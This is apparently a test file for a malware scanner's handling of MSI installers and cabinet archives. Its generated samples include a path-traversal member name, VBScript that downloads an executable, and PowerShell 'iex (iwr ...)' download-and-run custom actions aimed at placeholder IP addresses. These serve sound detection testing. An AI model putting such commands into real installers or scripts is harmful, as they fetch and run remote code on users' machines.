"""Windows Installer packages and cabinets. Generated harmless samples."""
import pytest

from zscan import libarchive, msi
from zscan.archives import Budget, Limits, iter_members
from zscan.scanner import Scanner
from zscan.yara_engine import YaraEngine

from samples import EICAR, build_cab, build_cfb, build_msi, msi_stream_name

needs_cab = pytest.mark.skipif(not libarchive.available("cab"), reason="libarchive without CAB support")


@pytest.fixture(scope="module")
def scanner():
    s = Scanner(YaraEngine(community=False))
    s.own_hashes = frozenset()
    return s


def scan(scanner, tmp_path, name, data):
    p = tmp_path / name
    p.write_bytes(data)
    return scanner.scan_file(p)


def paths(rep):
    return [n.path.split("!", 1)[1] for n in rep.iter_tree() if "!" in n.path]


@pytest.mark.parametrize("name", ["demo.cab", "Binary.CustomActionDll", "Icon.app.ico", "_x", "a"])
def test_stream_names_decode(name):
    assert msi.decode_name(msi_stream_name(name)) == name
    assert msi.decode_name(msi_stream_name(name, table=True)) == "!" + name


@needs_cab
def test_cabinet_members_are_scanned(scanner, tmp_path):
    rep = scan(scanner, tmp_path, "drivers.cab", build_cab({"readme.txt": b"hello", "tools\\e.com": EICAR}))
    assert rep.file_type == "cab"
    assert [p.replace("\\", "/") for p in paths(rep)] == ["readme.txt", "tools/e.com"]
    assert rep.verdict == "malicious"


@needs_cab
@pytest.mark.parametrize("limits, cut", [(Limits(), 1000), (Limits(max_work_bytes=1000), 0)], ids=["damaged", "too much"])
def test_names_in_a_cabinet_are_checked_where_unpacking_stops(limits, cut):
    cab = build_cab({"readme.txt": b"hello", "data.bin": bytes(3000), "..\\..\\Startup\\evil.exe": b"MZ"})
    members = list(iter_members(cab[:len(cab) - cut], "cab", Budget(limits)))
    assert members[0].data == b"hello" and not members[0].note
    assert [m.name.replace("\\", "/") for m in members if m.name][1:] == ["data.bin", "../../Startup/evil.exe"]
    assert members[-1].data is None and "Windows cabinet unpacking stopped: " in " ".join(m.note or "" for m in members)


@needs_cab
def test_msi_cabinet_and_custom_action_streams(scanner, tmp_path):
    pkg = build_msi({"demo.cab": build_cab({"readme": b"hello", "tool": EICAR}),
                     "Binary.Script": b'Set s = CreateObject("WScript.Shell")\r\n'},
                    tables={"_StringData": b"ProductName", "CustomAction": b"\0" * 8})
    rep = scan(scanner, tmp_path, "setup.msi", pkg)
    assert "Windows Installer package" in [f.title for f in rep.findings]
    assert paths(rep) == ["demo.cab", "demo.cab!readme", "demo.cab!tool", "Binary.Script"]
    assert rep.verdict == "malicious"


def test_script_custom_action_is_checked(scanner, tmp_path):
    script = (b'Set x = CreateObject("MSXML2.XMLHTTP")\r\nx.Open "GET", "http://203.0.113.9/p.exe"\r\n'
              b'CreateObject("WScript.Shell").Run "powershell -w hidden -enc SQBFAFgA"\r\n')
    rep = scan(scanner, tmp_path, "update.msi", build_msi({"Binary.Upd": script}))
    child = [c for c in rep.children if c.path.endswith("!Binary.Upd")][0]
    assert child.verdict != "clean" and rep.verdict != "clean"


def test_plain_ole_documents_are_not_installers(scanner, tmp_path):
    doc = build_cfb({"WordDocument": b"\0" * 4096})
    assert not msi.is_msi(doc)
    rep = scan(scanner, tmp_path, "letter.doc", doc)
    assert rep.children == [] and "Windows Installer package" not in [f.title for f in rep.findings]


def test_custom_action_table_is_read():
    from samples import build_msi_tables
    acts = [("SetDir", 51, "INSTALLDIR", "[ProgramFilesFolder]Demo"),
            ("Fetch", 50 | 0x400, "Cmd", 'powershell -w hidden -c "iex (iwr http://203.0.113.4/a)"')]
    assert msi.custom_actions(build_msi_tables(acts)) == [("SetDir", 51, "INSTALLDIR", "[ProgramFilesFolder]Demo"),
                                                           ("Fetch", 50 | 0x400, "Cmd", acts[1][3])]


def test_risky_command_custom_action_is_high(scanner, tmp_path):
    from samples import build_msi_tables
    pkg = build_msi_tables([("Fetch", 34, "TARGETDIR",
                             'powershell.exe -w hidden -c "iex (iwr http://203.0.113.4/a)"'),
                            ("Help", 34, "TARGETDIR", "notepad.exe readme.txt")])
    rep = scan(scanner, tmp_path, "setup.msi", pkg)
    high = [f for f in rep.findings if f.source == "msi"]
    assert [f.severity for f in high] == [4] and "powershell" in high[0].title
    assert rep.verdict != "clean"


def test_inline_script_custom_action_is_scanned(scanner, tmp_path):
    from samples import build_msi_tables
    script = 'Set s = CreateObject("WScript.Shell")\r\ns.Run "powershell -enc SQBFAFgA", 0\r\n'
    rep = scan(scanner, tmp_path, "tool.msi", build_msi_tables([("Go", 38, "", script)]))
    assert "Installer runs an inline VBScript custom action" in [f.title for f in rep.findings]
    child = [c for c in rep.children if c.path.endswith("!CustomAction/Go.vbs")]
    assert child and child[0].verdict != "clean"


def test_damaged_tables_mean_no_actions():
    assert msi.custom_actions(build_msi({"a": b"x"}, tables={"_StringPool": b"\x01"})) == []
